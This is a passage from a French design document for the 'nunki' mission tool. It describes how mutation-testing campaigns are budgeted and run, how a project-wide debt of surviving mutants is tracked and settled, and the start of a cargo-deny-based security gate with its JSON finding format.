   après elle, sous le même délai : c'est une limite, écrite. Ce qu'on perd : un
   vrai survivant hors de l'échantillon passe la mission, et c'est la
   campagne hors mission (plus bas) qui le trouverait. Après la mise à
   jour, une campagne enregistrée comme arrêtée à son délai d'avant — le
   budget lui-même — est due de nouveau une fois, puisque le délai est
   désormais plus long.

   **Des campagnes hors mission, lancées par l'humain.** `nunki` n'a aucun
   ordonnanceur : `nunki mutants run --slot <slot>` en lance une quand
   l'humain le veut, sous trois formes. Sans option, sur les fichiers
   changés depuis la dernière campagne hors mission terminée, chacun muté en
   entier, qui rattrape ce que les échantillons ont laissé : `NUNKI_BASE`
   est l'arbre vide, si bien que chaque ligne d'un fichier remis compte pour
   changée (mesuré sur cargo-mutants 27.1.0 : `--in-diff` contre lui donne
   les mêmes mutants que `--file`), et qu'un fichier retiré, ou sans rien à
   muter, est une mesure de rien — sans point de fourche, `--file` sur l'un
   ou l'autre ne laisse aucun `outcomes.json`, que le script lit comme une
   campagne qui n'a pas pu tourner, et la suivante remesurerait le même
   intervalle sans fin (mesuré aussi). Avec `--whole`, sur tout le code et sans point
   de fourche : chaque fichier suivi, que chaque stack lit à sa façon
   (mesuré sur cargo-mutants 27.1.0 : un chemin qui n'est pas du Rust est
   ignoré) ; seule celle-ci ferme la limite de la contre-épreuve. Sans campagne
   terminée, la première forme est refusée et nomme `--whole` ; sur une base
   qui n'a pas bougé depuis, rien ne part. La troisième, `--owed`, sur les
   survivants de la dette par leur nom, est plus bas : c'est ce qui solde
   ceux qu'un test tue.

   Elle tourne sur la base telle que le dépôt de l'humain l'a — le commit
   que l'hôte enregistre, jamais une ref du slot —, de bout en bout, dans
   un slot qu'aucune mission ne tient, sans que le checkout du slot bouge.
   Elle a sa copie et ses caches à elle, où seul le code de la base a
   tourné : son conteneur de preuve ne monte que le miroir du slot et le
   script de campagne de chaque stack, en lecture seule, aucun dossier de
   mission. Une source absente refuse le lancement. Un slot qu'une mission
   tient est refusé, en la
   nommant ; un slot où aucune mission n'a jamais tourné aussi, faute de
   conteneur. Pas de budget, donc pas d'échantillon : c'est ici que le tout
   se mesure, sous un délai qui n'arrête qu'une campagne bloquée
   (`--minutes`, 720 par défaut). Son dossier en vol est celui du slot,
   celui que toute porte de la copie consulte, marqué hors mission : la
   lecture d'une mission le refuse — le lancement de sa campagne, celui de
   son run — en nommant `nunki mutants status`, si bien qu'une campagne hors
   mission n'est jamais enregistrée comme celle d'une mission.

   **Demander ne lance jamais.** `nunki mutants run` refuse tant qu'une
   campagne est déposée dans le slot. `nunki mutants status` la relit — il
   interroge le conteneur, au contraire de `nunki mission mutants --status`
   — et ne lance jamais rien : une boucle qui l'interroge attend sans
   lancer. Relue, une campagne qui a dit avoir fini et a mesuré, par les
   mêmes règles qu'une campagne de mission, entre dans la **dette** du
   projet (`mutants-debt.json`, au HQ), le registre des équivalences
   appliqué. Une campagne sur tout le code la remplace. Une campagne sur les
   fichiers changés depuis y remplace, pour chacun d'eux — retirés et
   renommés compris —, ce qui était dû par ce qu'elle y a trouvé, et laisse
   tels quels les survivants des fichiers inchangés : la règle de la
   reconstruction (plus haut), et son hypothèse, qu'un mutant mesuré dans un fichier que
   personne n'a changé depuis existe encore et survit encore. Aucun hunk
   n'est lu. Remesurer les seules lignes changées laissait dû un survivant
   que personne n'avait remesuré, à une ligne qu'une édition avait
   déplacée, et un nouveau survivant pouvait prendre son entrée sous la
   même clé : la description nomme la fonction, pas la position (mesuré sur
   cargo-mutants 27.1.0 : `a > b && c > d` donne deux survivants `replace >
   with == in keep`). Les survivants d'un fichier viennent donc tous d'une
   même campagne, et deux sous la même clé restent deux ; un survivant
   retrouvé porte ce que sa campagne en a dit, jamais ce qu'en disait une
   plus ancienne. Une campagne déposée avant cette règle, sur les seules
   lignes changées, ne retire rien par fichier ; dans tous les cas, un
   survivant trouvé sous un identifiant déjà dû remplace son entrée, si bien
   que deux entrées de la dette n'ont jamais le même. Une campagne arrêtée
   court, ou qui n'a rien mesuré, laisse la dette telle qu'elle était. Une
   campagne par nom, `--owed`, n'y touche qu'aux survivants qu'elle a nommés
   (plus bas).

   **Le HQ tranche la dette une fois pour le projet, dans le registre des
   équivalences que les missions lisent**, plutôt qu'une fois par mission
   qui retombe sur le même mutant. `nunki mutants debt` la liste : chaque
   survivant, le commit qui l'a trouvé, la proposition du registre s'il en
   porte une, et les survivants qui partagent une mutation.
   `--equivalent <survivant> --because <pourquoi>` inscrit l'avis au
   registre, aux mêmes conditions qu'un avis de mission : la dette ne porte
   qu'un survivant sur ce fichier et cette description, et le code que la
   mutation remplace n'apparaît qu'une fois dans son fichier, lu au commit
   qui l'a trouvé dans le dépôt de l'humain — jamais dans un slot, qu'une
   mission suivante réutilise. L'entrée nomme pour mission la campagne qui
   l'a trouvé, `off-mission-` et les douze premiers caractères de son
   commit. Le registre d'abord, la dette ensuite : hors mission, rien
   d'autre ne porte l'avis, si bien qu'un avis que le registre ne peut
   prendre n'est rien — le verbe le dit, le survivant reste dû, et seul un
   test le solde. Une dette qui ne peut être écrite une fois l'avis pris est
   dite telle, l'avis au registre et le survivant encore listé ; la même
   commande redonnée solde la dette sans rien inscrire deux fois — l'entrée
   remplace la sienne, et une ratification déjà inscrite par le même
   humain, pour la même campagne, ne l'est pas de nouveau.
   `--ratify <survivant>` ratifie la proposition du registre, avec sa
   phrase : l'entrée garde son origine et inscrit la ratification à côté,
   comme sur une mission. Mais une proposition de la dette reste sur son
   survivant d'une campagne à l'autre, quand celle d'une mission est refaite
   à chaque campagne et levée avec l'avis : si l'entrée dont elle vient a
   été levée ou remplacée depuis, la ratifier remettrait un avis levé, ou
   écraserait un avis plus récent sur la même mutation. L'entrée n'est donc
   celle de la proposition que telle qu'elle était — même mutation, même
   mission, même commit, même date, même phrase : levée puis redonnée, sur
   la même campagne même, c'est un autre avis. Sinon la ratification est
   refusée, le registre et la dette laissés tels quels, la liste la dit
   telle, et `--equivalent` tranche de nouveau. Une proposition sur un
   survivant qui partage sa mutation avec un autre de la dette est refusée
   aussi : le registre ne les distingue pas, et seul un test les solde.
   `--ratify --all` imprime chaque proposition ratifiable, puis ratifie
   exactement la liste imprimée, en une seule écriture du registre, ou
   rien. Un survivant tranché quitte la
   dette ; la campagne suivante qui le retrouve, son code inchangé, le
   rapporte comme une proposition du registre, qui propose et ne tranche
   jamais : après une campagne sur tout le code, `--ratify --all`. La dette
   est lue et écrite sous son propre verrou ; `nunki mutants status` le
   prend avant d'oublier la campagne qu'il relit, qui reste déposée tant
   qu'il est tenu, et relit sous lui le dossier en vol : une campagne qu'un
   autre `status` a déjà relue ne l'est pas deux fois, et le dossier d'une
   campagne suivante n'est pas oublié à sa place.

   Ce qu'on perd : ces cas ne sont rattrapés que quand l'humain lance une
   campagne ; le minimum conseillé est une campagne sur tout le code avant
   chaque mise en production. Limite, écrite : le disque. Le balayage et le
   plancher de 2 Gio valent pour elle comme pour une campagne de mission,
   mais ce que le balayage libère sur un gros crate n'est pas mesuré
   (environ 11 Go par heure sans lui) ; sur un disque presque plein et
   partagé, le plancher l'arrêtera avant la fin.

   **Ce qui solde le reste de la dette : une mission de durcissement, puis
   une campagne par nom.** `nunki mission new <mission> --branch <branche>
   --harden` cadre une mission au niveau `standard`, sous la forme code seul,
   dont le brief tient en une ligne : tuer ces survivants. `nunki` fige dans
   son en-tête (`hardening:`) les survivants qu'elle prend à la dette, et
   écrit son lot et son brief, qui les nomme un à un. Figés plutôt que lus
   dans la dette, qu'une campagne ou un avis peut changer sous une mission
   déjà cadrée. Elle prend, dans l'ordre de la dette, les plus anciens
   d'abord, ceux qu'une stack sait mesurer par leur nom — son `mutation.sh`
   le dit (plus bas) — et dont le fichier n'a pas changé, dans le dépôt de
   l'humain, entre le commit qui les a trouvés et la base : un nom porte une
   ligne et une colonne, et un fichier changé depuis peut l'avoir déplacé.
   Elle laisse ceux que le registre propose comme équivalents — aucun test
   ne les tue, et `--ratify` les solde ; tous, quand le registre ne peut être
   lu pour dire qu'une proposition est tombée — et n'en prend pas plus que
   le budget de sa campagne n'en mesure au rythme du projet, pour que sa
   porte 7 les mesure tous plutôt qu'un échantillon. C'est un but, pas une
   garantie : le rythme est celui que le projet a au cadrage, et la campagne
   mesure aussi ce que la branche change. Si le rythme monte avant le
   lancement, ou si la branche ajoute du code à muter, l'union ne tient plus
   dans le budget, et la campagne en mesure un échantillon, comme toute
   autre. Le verbe dit combien restent dus, et pourquoi ; une dette qui n'a
   rien à lui donner ne cadre rien.

   Une mission qui n'écrit que des tests n'atteint aucun mutant par son
   diff : un fichier sous `tests/` n'est jamais muté (mesuré sur
   cargo-mutants 27.1.0). Sa porte 7 remesure donc ses survivants **par leur
   nom**, en plus de ce que sa branche a changé, par le filtre de la règle du
   budget. Sa campagne est toujours complète. Ses chemins sont ceux que la
   branche a touchés et les fichiers de ses survivants, et son empreinte
   porte leur contenu et les noms : un rebase qui change un de ces fichiers
   est un autre contenu. Le script reçoit les noms dans
   `NUNKI_MUTATION_NAMES`, liste ce que sa portée atteint et les mutants
   nommés dans les fichiers donnés, et tourne sur l'union des deux listes,
   par nom, sous un seul `-F` : mesuré sur 27.1.0, deux `-F` prennent ce que
   l'un ou l'autre prend, et un `-F` choisit dans `--in-diff` ou `--file`,
   jamais au-delà. L'échantillon du budget est tiré de cette union. Le
   script Next confie à Stryker l'étendue de chaque survivant, à côté des
   lignes changées, dans un seul `--mutate`. Un nom absent du code — sa ligne a bougé, ou le code qu'il remplace a changé —
   fait une campagne qui n'a rien mesuré, et qui le dit : tournée sans lui,
   elle compterait tué un mutant qu'elle n'a jamais essayé. Mesuré aussi : un
   module `#[cfg(test)]` ajouté en fin de fichier laisse les noms tels quels,
   une ligne ajoutée au-dessus les décale tous. Avec Stryker, une étendue
   qui ne porte plus le mutant nommé, son mutateur et ce qu'il écrit, ne
   mesure rien non plus (mesuré sur 10.0.0). Le brief le dit au codeur.
   Ce que sa branche change au code est mesuré comme dans toute mission.

   Ses tests ne soldent la dette qu'une fois sur la base. `nunki mutants run
   --owed` remesure les survivants de la dette par leur nom, et rien
   d'autre, sur la base telle que le dépôt de l'humain l'a, ceux qui sont
   mesurables aux mêmes conditions : le point de fourche est le commit de la
   base lui-même, si bien que le diff est vide et que seuls les noms
   tournent. Relue, chacun qu'un test tue quitte la dette, chacun qui survit
   encore y revient, trouvé à ce commit, et les autres restent tels quels.
   Ce que la dette a mesuré en dernier ne bouge pas : une campagne sur ce qui
   a changé depuis repart de la dernière qui a mesuré des fichiers. Sans
   elle, le survivant d'un fichier que personne ne change plus resterait dû
   jusqu'à la prochaine campagne sur tout le code. Une campagne reçoit au
   plus 64 Kio de noms : Linux refuse de lancer un programme dont un
   argument ou une variable d'environnement dépasse 128 Kio — lu, pas
   mesuré —, et entre plusieurs stacks les noms voyagent dans l'argument
   unique de `sh -c`. Au-delà, les plus anciens d'abord, et la campagne
   suivante prend la suite, puisqu'un survivant retrouvé revient en fin de
   dette.

   Limites, écrites : la stack Python ne mesure pas par nom, et ses
   survivants attendent une campagne sur tout le code ; un survivant Next
   que la dette tient d'un script plus ancien porte un identifiant sans
   étendue, une campagne à qui on le confie ne mesure rien, et c'est
   `nunki mutants run --whole` qui remplace la dette ; une base qui bouge
   après le cadrage et change le fichier d'un survivant fait une campagne qui
   ne mesure rien, et c'est une nouvelle mission de durcissement qui le
   reprend.

   **Le contrat de `mutation.sh` s'enrichit**, tout en restant facultatif
   pour une stack qui ne veut pas de contre-épreuve qui reparte de la
   campagne :
   - une ligne `# nunki-tool-version: <commande>`, que `nunki` lance dans la
     copie propre, là où la campagne lance le script de la stack — son propre
     dossier quand le projet en porte plusieurs —, pour lire la version de
     l'outil (sans elle, chaque campagne est complète). Une version illisible
     rend la campagne complète, et sa raison nomme la stack, la commande et
     ce qu'elle a répondu ;
   - des lignes par fichier avant la ligne de fin,
     `{"measured":"<chemin>","tried":N,"found":M}`, annoncées par
     `"by_file":true` sur la ligne de fin, qui font ses totaux. Les trois
     scripts livrés les donnent, sur les lignes changées (plus haut) ;
   - `"missed":K` sur la ligne de fin, le nombre de survivants que l'outil a
     rapportés, pris dans son propre compte (plus haut). Le script Rust lit
     tout dans le `outcomes.json` de cargo-mutants — chaque résultat y porte
     le nom, le fichier et l'étendue de son mutant, et le fichier se termine
     sur les totaux de l'outil — et **écrit chaque ligne JSON avec `jq`**
     (1.6, celui de l'image) : aucune ligne n'est plus échappée à la main.
     Mesuré sur 27.1.0 avec une tabulation et un saut de ligne dans des noms
     de fichiers : les dix survivants sont enregistrés, chacun sous son
     fichier. Là où `nunki` affiche le nom d'un survivant, ses caractères de
     contrôle sont échappés, tabulation et saut de ligne compris. Les
     scripts Python et Next écrivent leurs lignes avec un encodeur JSON et ne
     donnent pas ce compte : leurs outils ne tiennent pas de total à eux sur
     les fichiers touchés, et un compte tiré de la liste qui fait les lignes
     s'accorderait toujours avec elles ;
   - une ligne `# nunki-by-name: NUNKI_MUTATION_NAMES`, qui dit que le
     script lit les noms que `nunki` lui confie (plus haut, ce qui solde la
     dette). `nunki` n'en confie qu'à une stack dont le script la porte, lue
     dans le home du projet pour choisir les survivants, et de nouveau dans
     la copie propre avant de lancer : un script qui ignorerait les noms
     mesurerait d'autres mutants que ceux nommés, sans rien dire ;
   - une ligne `# nunki-by-name-anywhere: NUNKI_MUTATION_NAMES`, à côté de
     la précédente : un nom est cherché dans tous les fichiers de la stack,
     pas seulement dans ceux qu'on lui confie. La contre-épreuve ne confie
     par nom les survivants des fichiers inchangés qu'à une stack dont le
     script porte les deux lignes, lu dans la copie propre comme il
     tournera : leur confier aussi ces fichiers ferait muter de nouveau tout
     ce que la branche y a changé. Une autre reçoit les fichiers de ses
     survivants, remesurés entiers comme s'ils avaient changé. Les scripts
     Rust et Next la portent ;
   - un diff contre `NUNKI_BASE` lu sans détection de renommage ;
   - **des chemins pris à la lettre.** Un chemin que `nunki` confie à une
     campagne peut porter une espace, un deux-points, un guillemet, un
     caractère hors ASCII ou ressembler à une pathspec : le script les garde
     dans ses paramètres positionnels, ne les coupe jamais sur une espace, et
     les passe à git après `--` avec `--literal-pathspecs`. Mesuré avec
     cargo-mutants 27.1.0 sur des fichiers nommés `:!*.rs`,
     `src/with space.rs`, `src/with:colon.rs`, `src/with"quote.rs` et
     `src/é.rs` : l'ancien script n'en trouvait ni n'en essayait aucun et
     rapportait une campagne finie ; le nouveau trouve leurs 25 mutants. De
     son côté, la liste des fichiers touchés de la porte 7 se lit séparée par
     des NUL : un nom qui porte un guillemet ou un caractère hors ASCII y
     reste tel quel, au lieu de la forme entre guillemets que git en donne
     ligne à ligne ;
   - `NUNKI_MUTATION_JOBS`, la valeur de `mutation_jobs` (`nunki.yaml`, un
     entier d'au moins 1, 1 par défaut) : combien de mutants la campagne peut
     jouer à la fois. Mesuré sur `nunki` lui-même, deux jobs gagnent 13 % et
     doublent le disque, et un job par cœur a changé la réponse (des
     survivants devenus délais dépassés, comptés tués) : d'où 1 ;
   - **le cache de build est laissé comme la campagne l'a trouvé.** Après une
     campagne, terminée, échouée ou arrêtée par `nunki`, le cache tient ce
     que le code non muté demande et rien de ce qu'un mutant a construit.
     Mesuré : sans cela, une trentaine de campagnes laissaient 6,8 millions
     de fichiers dans `target/debug/deps`, et un mutant passait de 7 à 70 s.
     `nunki check --slot` porte une ligne sur ce cache, **ambre** au-delà de
     250 000 fichiers ou de 50 Gio — un verdict montré et compté, jamais
     rouge, jamais vert ;
   - **pendant la campagne, le script Rust balaie et surveille le disque.**
     L'image garde les informations de débogage à côté des objets : chaque
     reconstruction d'un mutant écrit des `.dwo` sous de nouveaux noms, et
     rien ne les retirait avant la fin de la campagne. Mesuré sur un crate
     dont un mutant prend 47 s : environ 240 Mo par minute, 11 Go par heure,
     et une campagne arrêtée par `No space left on device` après 11 mutants.
     Toutes les 30 secondes, un `.dwo` de `target/debug/deps` s'en va quand
     son nom n'est pas sur la liste du cache et qu'aucune construction n'a
     touché son fichier depuis dix minutes ; au-dessus d'un job, de même dans
     les copies. Une reconstruction relie chaque unité inchangée depuis la
     session incrémentale de rustc sous un nouveau nom, ce qui bouge l'heure
     de changement d'état (`-cmin`) du fichier, même sous une vieille date
     de modification : un fichier qu'une construction utilise encore la voit
     bouger, et ses noms en trop ne coûtent rien. Ce qui remplit le disque,
     c'est un fichier qu'aucune construction n'utilise plus — une unité
     qu'un mutant a changée, et celle qu'elle a remplacée — que seuls des
     noms de `deps` tiennent : son heure s'arrête, et dix minutes plus tard,
     tous ces noms s'en vont.
     Aucun test ne lit un `.dwo`, mais une construction en cours, si :
     mesuré sur cargo-mutants 27.1.0 et ce dépôt, 48 mutants, balayés dès
     leur écriture et jusque dans les dossiers incrémentaux de rustc, un
     mutant qui compile a échoué sur `failed to build archive … No such file
     or directory` et a été compté non viable au lieu de tué — un survivant
     pourrait s'y cacher. D'où les dix minutes, et les dossiers
     incrémentaux, jamais balayés. Mesuré sur ce dépôt, mêmes 48 mutants en
     place : les résultats sont les mêmes, mutant par mutant, avec et sans
     balayage (40 tués, 8 non viables), et le balayage a retiré 5 946 noms,
     dont les fichiers pesaient environ 120 Mo, en 19 minutes ; la place
     libérée n'est pas mesurée. La fuite de ce dépôt est faible ; sur le
     crate qui l'a montrée, ce que le balayage y retire n'est pas mesuré.
     Une campagne arrêtée au plancher n'écrit rien dans `MUTANTS.json`, et
     la porte 7 la lit comme toute campagne qui n'a rien mesuré : rouge, et
     renvoyée au codeur, qui n'y peut rien. C'est une limite, écrite.
     Chaque balayage lit aussi l'espace restant sous `target/`. Sous 2 Gio,
     l'outil est arrêté et la campagne échoue en le disant, avec l'espace
     restant et le plancher ; sous 2 Gio au départ, elle ne démarre pas. Le
     plancher est un choix, pas une mesure. Un espace illisible est dit, et
     la campagne n'est alors pas surveillée. Une campagne qui n'est pas allée
     au bout nomme le statut de l'outil, et n'explique que celui-là.

   **C'est `nunki` qui la lance, pas l'humain** : sinon le moniteur s'arrête
   pour un verbe qu'il aurait pu taper lui-même — pour la campagne que
   personne n'a démarrée, ou pour la contre-épreuve que le `HEAD` final
   attend. Une
   porte que rien ne peut jouer arrête le flux —
   c'est ce qui le garde honnête — mais celle-ci est la seule dont l'obstacle
   soit à la portée de `nunki` : sans campagne, il lance la campagne ; au
   `HEAD` final, toutes les autres étapes dues vertes, sans mesure sur ce
   contenu, il lance la contre-épreuve ; et il regarde de nouveau au tour
   suivant. Entre les deux, un autre contenu ne lui fait rien lancer (plus
   haut, « Une campagne, puis une contre-épreuve »).
   `nunki mission mutants` reste, pour l'humain qui en veut une à la main.
   Sans option, il en lance une dès qu'aucune n'est en vol : une boucle qui
   l'interroge pour attendre la fin en relance une à chaque fin. Pour suivre
   une campagne sans risquer d'en lancer une, `nunki mission mutants <id>
   --status` ne fait que lire le dossier de la campagne en vol et son
   journal — il ne demande rien au conteneur et ne relit rien — puis les
   campagnes enregistrées ; `nunki mission status` en donne la même ligne.
   **Seulement si elle est seule** : une porte 6 injouable à côté, et
   l'heure de mutation serait dépensée devant un mur que rien ne bouge.

   **Et `--again`, pour ce que l'empreinte ne voit pas.** L'empreinte porte sur les fichiers touchés, mais la réponse
   d'une campagne dépend aussi de ce avec quoi elle a tourné : le
   `mutation.sh` de la stack, la version de l'outil, une exclusion ajoutée
   depuis. Rien de tout cela ne bouge l'empreinte, et sans verbe la seule
   façon de repasser outre serait de supprimer `MUTANTS.json` à la main — ce
   qui casse le montage : le moteur remplace le fichier manquant par un
   répertoire et la mission tombe sur `Is a directory (os error 21)`. Un verbe coûte moins cher que le
   contournement qu'il remplace. `--again` ne touche pas à une campagne en
   vol — celle qui tourne est rapportée comme telle — et reste **une décision
   humaine** : le moniteur ne redemande jamais de lui-même, puisque rejouer
   coûte l'heure que la section 7 compte.

   **Une campagne arrêtée court est incomplète, et c'est au HQ de choisir.**
   Arrêtée à son délai (le budget et sa moitié, plus haut), une campagne
   n'écrivait rien
   dans `MUTANTS.json` : la porte 7 trouvait ensuite l'échec laissé sur la
   même empreinte, renvoyait la mission au codeur avec « cette campagne a
   déjà tourné et n'a rien mesuré », et les survivants déjà rapportés ne
   voyageaient que dans ce texte.

   Arrêtée à son délai, une campagne l'est **entière**. Le seul pid tenu au
   dossier est celui du script, et l'arrêter seul laisserait `cargo-mutants`,
   ses compilations et ses binaires de test rattachés à un autre parent et
   réécrivant la copie propre en place. L'arrêt passe donc par l'étiquette
   `NUNKI_RUN` de la campagne, que porte tout ce qu'elle a lancé, à toute
   profondeur : `TERM`, puis `KILL`. Puis le conteneur est interrogé de
   nouveau sur ce qui porte encore l'étiquette ; un zombie, qui n'exécute
   rien, ne compte pas. Si rien ne reste, ou si le conteneur est arrêté ou
   parti, la campagne est enregistrée comme suit, oubliée, et la copie propre
   de `HEAD` est remise à son commit par le rafraîchissement que prend toute
   porte. Le verbe dit que la copie a été remise, ou qu'elle ne l'a pas été,
   et pourquoi. S'il reste quelque chose, ou si la question n'a pas pu être
   posée, le dossier de la campagne **reste**, et toute porte de la copie
   reste fermée. Rien n'est enregistré comme arrêté, et la campagne est
   rapportée en vol au-delà de son délai, avec les pids restants ou la
   raison ; la lecture suivante tente l'arrêt de nouveau. Une campagne gelée
   reste comptée en vol.

   Désormais, ce que le journal de l'outil
   tenait est enregistré, marqué `"stopped": {"by": "deadline",
   "minutes": N}`, avec les décisions du HQ reportées comme à tout rejeu, et
   **sans compte** : la part d'une partie de campagne est la part du mauvais
   tout. Une campagne incomplète **ne rend jamais la porte 7 verte**, ne
   répond jamais à `nunki push`, et ne sert jamais de base à une
   contre-épreuve. La porte 7 sur elle attend le HQ — un **mur**, ni un volet ni
   une campagne due — et le moniteur s'y arrête en nommant les deux voies :
   relever `mutation_minutes` et `nunki mission reframe --yes`, ce qui doit
   une nouvelle campagne dès que la borne dépasse celle où elle s'est
   arrêtée ; ou envoyer au codeur les survivants déjà rapportés par
   `nunki mission iterate <mission> --because <pourquoi>` (4.5). La porte et
   le lanceur en décident par la même fonction, et ne peuvent pas se
   contredire.

   **Le HQ peut annuler une campagne en vol.**
   `nunki mission mutants <mission> --cancel --because <pourquoi>` l'arrête
   comme le délai, par la même fonction : entière et confirmée. Une fois
   l'arrêt confirmé seulement, il l'enregistre incomplète avec
   `"stopped": {"by": "cancelled", "because": …}`, écrit la raison dans
   `FOLLOWUP_HQ.md`, et remet la copie propre à son commit. S'il reste
   quelque chose, ou si la question n'a pas pu être posée, le verbe échoue
   en nommant les pids ou la raison. Le dossier de la campagne reste alors,
   aucune porte de la copie ne s'ouvre, rien n'est enregistré, et le même
   verbe retente l'arrêt. La mission reste à ses portes, où
   `iterate --because` ou `mutants --again` la reprennent.

   Un changement de profil arrête la campagne en vol de la même façon, mais
   un reste n'y fait pas échouer la bascule. Les conteneurs de l'agent et
   de la preuve sont retirés juste après, et tout ce qu'ils tiennent part
   avec eux. Le dossier de la campagne n'est oublié qu'une fois ces
   conteneurs retirés, jamais avant ; si le retrait échoue, il reste.

   Une campagne déjà finie est relue et
   son résultat gardé ; une campagne gelée est refusée, parce que le signal
   n'atteindrait pas un conteneur en pause et que l'oublier laisserait une
   campagne que personne ne suit. Limites, écrites : une campagne arrêtée
   court remplace celle du dossier, et une décision du HQ sur un survivant
   qu'elle n'avait pas encore atteint n'est pas reportée au-delà d'elle — le
   registre des équivalences du projet la propose de nouveau à la campagne
   suivante ; sur une campagne arrêtée, le report ne garde que le jumeau
   exact d'un survivant décidé, et échoue fermé pour le reste.

   Une campagne dont le script a fini n'est pas une campagne finie : ce
   qu'il a lancé lui survit, rattaché à un autre parent. Avant d'être relue
   et oubliée, elle est donc arrêtée de la même façon, et l'arrêt confirmé ;
   sinon elle reste en vol, son dossier avec elle. Une campagne sur laquelle
   le moteur n'a pas répondu n'est jamais oubliée : ne pas savoir n'est pas
   savoir qu'elle est finie. Un conteneur ne compte comme disparu que si le
   moteur, interrogé, l'a dit ; un moteur injoignable ne dit rien.

8. **sécurité mécanique** : audit des dépendances, scan de secrets, analyse
   statique, par stack, dans `security.sh`.

   Elle est la porte du **codeur et de l'intégrateur**, jamais de l'agent de
   sécurité : lui attaque ce qui tourne et doit des constats, pas un rapport
   d'outil. C'est un script de stack, monté en lecture seule à
   `/work/stack/security.sh`, absent ou non exécutable la porte **échoue**,
   comme la batterie.

   **Elle n'est pas la batterie.** Une batterie joue des tests et une
   analyse statique — côté Rust, `clippy` et
   `cargo deny check bans licenses sources`. Ce qu'aucune stack ne joue
   aujourd'hui, ce sont les **vulnérabilités connues** et le **scan de
   secrets**. Et l'intégrateur ne joue pas `prepush.sh` mais `system.sh` :
   une vérification glissée dans la batterie ne tournerait jamais sur ses
   commits, alors que le tableau l'exige « idem sur ses commits ». Enfin un
   avis paraît **sans que le code bouge**, ce qui est une cadence à soi.

   **Le contrat, et il est agnostique à la stack.** C'est la règle de la
   porte 7 appliquée ici : `mutation.sh` émet une ligne JSON par survivant et
   `nunki` ne sait rien de cargo-mutants. De même, `security.sh` fait tout le
   travail propre à son écosystème et émet **un objet JSON par ligne**, un par
   constat :

   ```json
   {"id":"…","kind":"unmaintained","where":"paste 1.0.15","via":"alloy",
    "fix":"","accepted":"archivé en amont; alloy l'impose",
    "was_at_base":true}
   ```

   - `id` — l'identifiant de l'écosystème, **opaque** pour `nunki` ;
   - `kind` — `vulnerability`, `unmaintained`, `secret`, `lint` : les seules
     classes sur lesquelles `nunki` raisonne ;
   - `where` — où, pour un humain : paquet et version, ou `fichier:ligne`
     pour un secret ;
   - `fix` — ce qui le corrige. **Vide veut dire qu'il n'en existe pas**, et
     c'est le discriminateur de tout ce qui suit ;
   - `accepted` — la raison, lue par le script dans le mécanisme d'exception
     **propre à l'écosystème** ; absent si le constat n'est pas accepté ;
   - `was_at_base` — le constat était-il déjà là sur la base de la mission.
     C'est ce qui sépare ce que la branche a apporté de ce que le dépôt
     portait déjà ;
   - `via` — la dépendance **directe** par laquelle le constat est entré,
     absente quand il porte déjà sur une dépendance directe.

   **`via` remplace une propagation dont on n'a pas besoin.** La question
   semblait être « une lib que le propriétaire veut conserver protège-t-elle
   aussi ses dépendances ? ». Elle ne se pose pas : **une dépendance
   transitive n'est remplaçable par personne** — ce n'est pas le projet qui
   la choisit, c'est son parent. Les seules issues sont de la monter dans la
   contrainte du parent, ou de remplacer **le parent**, qui est une
   dépendance directe et relève donc de la règle ordinaire. Ce qui manque à
   l'agent n'est pas un héritage, c'est de savoir quel parent aller voir.

   `nunki` décide sur ces sept champs et rien d'autre : ce qui n'était pas à
   la base et n'est pas `accepted` est rouge ; ce qui y était déjà est un
   constat ; `accepted` avec un `fix` non vide est une exception périmée.
   Aucune de ces règles ne nomme un outil.

   C'est ce qui rend les stacks suivantes possibles sans toucher au cœur :
   Rust rend `deny.toml` et `cargo-deny`, Python son propre auditeur et sa
   propre liste, Next.js la sienne, Solidity une analyse statique qui n'a
   même pas de notion de dépendance vulnérable. Chacune garde **sa
   convention**, ce qui est la raison même pour laquelle les exceptions
   restent dans `deny.toml` côté Rust.

   **Le fragment Rust, en exemple travaillé.** Tout ce qui suit est le
   contenu de `security.sh` pour Rust, jamais du code de `nunki`.

   **Un seul outil, `cargo-deny`**, plutôt que `cargo-deny` pour la porte et
   `cargo-audit` pour le rapport. Deux outils, ce sont deux fichiers
   d'exception — `deny.toml` et `.cargo/audit.toml` — que deux projets
   n'utilisent pas forcément pareil. Une exception écrite
   dans l'un et lue dans l'autre ne compte pas : la porte rougit sur ce qui
   a été accepté, ou se tait sur ce qui ne l'a pas été.

   La raison est plus forte que l'économie d'un fichier. Mesuré sur
   cargo-deny 0.20.2, son rapport JSON porte, par constat :
   `code` (la classe, d'où `kind`), `advisory.informational` (`unmaintained`
   et les autres), une note `Solution: Upgrade to >=0.2.23` (d'où `fix`), et
   **`graphs[].parents`, la chaîne de dépendances** — d'où `via`.
   `cargo-audit` ne donne pas ce graphe. Le tri d'un fichier fait donc gagner
   le champ qui manquait.

   Un bémol assumé : `fix` sort d'une chaîne de notes et non d'un tableau
   typé comme le `versions.patched` de `cargo-audit`. C'est au script de
   l'extraire, donc cela ne remonte pas dans le cœur, mais c'est plus fragile
   qu'un champ structuré.

   **Les deux vues viennent de deux configurations, pas de deux outils.**
   `--config <chemin>` désigne le fichier à lire, donc une configuration sans
   `ignore` rend la vue **non filtrée** — tout, y compris ce qui est
   accepté — et `deny.toml` rend la vue du projet, dont la liste `ignore`
   fournit les `accepted`. Mesuré : avec l'avis dans `ignore`,
   `cargo deny check advisories` répond `advisories ok`, sortie 0 ; avec une
   configuration vide, il le signale.

   Aucune isolation n'est nécessaire : ni bac à sable, ni clone, ni fichier
   renommé. Ce ne serait pas vrai avec `.cargo/audit.toml` dans le tableau,
   puisque `cargo-audit` n'a pas d'équivalent de `--config` et qu'il faudrait
   sortir du répertoire du projet pour ne pas le lire. Un outil de moins,
   et le problème avec.

   **Et la base d'avis se lit hors ligne.** `--offline` avec un `db-path`
   que l'hôte a rempli suffit : mesuré, cargo-deny trouve la
   vulnérabilité sans réseau. Cela lève l'objection écrite dans le
   `prepush.sh` de la stack Rust, qui excluait `cargo deny check advisories`
   du conteneur parce que son étape `advisories` va chercher sa base sur
   github.com — une forge, et aucune forge n'entre dans la liste blanche d'un
   agent.

   **Fin de l'exemple ; ce qui suit vaut pour toute stack.**

   **La base d'avis ne peut pas être téléchargée par l'agent.** Vrai de tout
   écosystème — un auditeur lit une base publiée quelque part, et cet endroit
   est hors de la liste blanche d'un agent. Côté Rust c'est
   `https://github.com/RustSec/advisory-db.git`, donc **github.com**, donc une
   forge, et aucune forge n'entre dans la liste blanche d'un agent (4.1 bis ;
   `nunki check` est rouge si une y apparaît). La base est donc rafraîchie
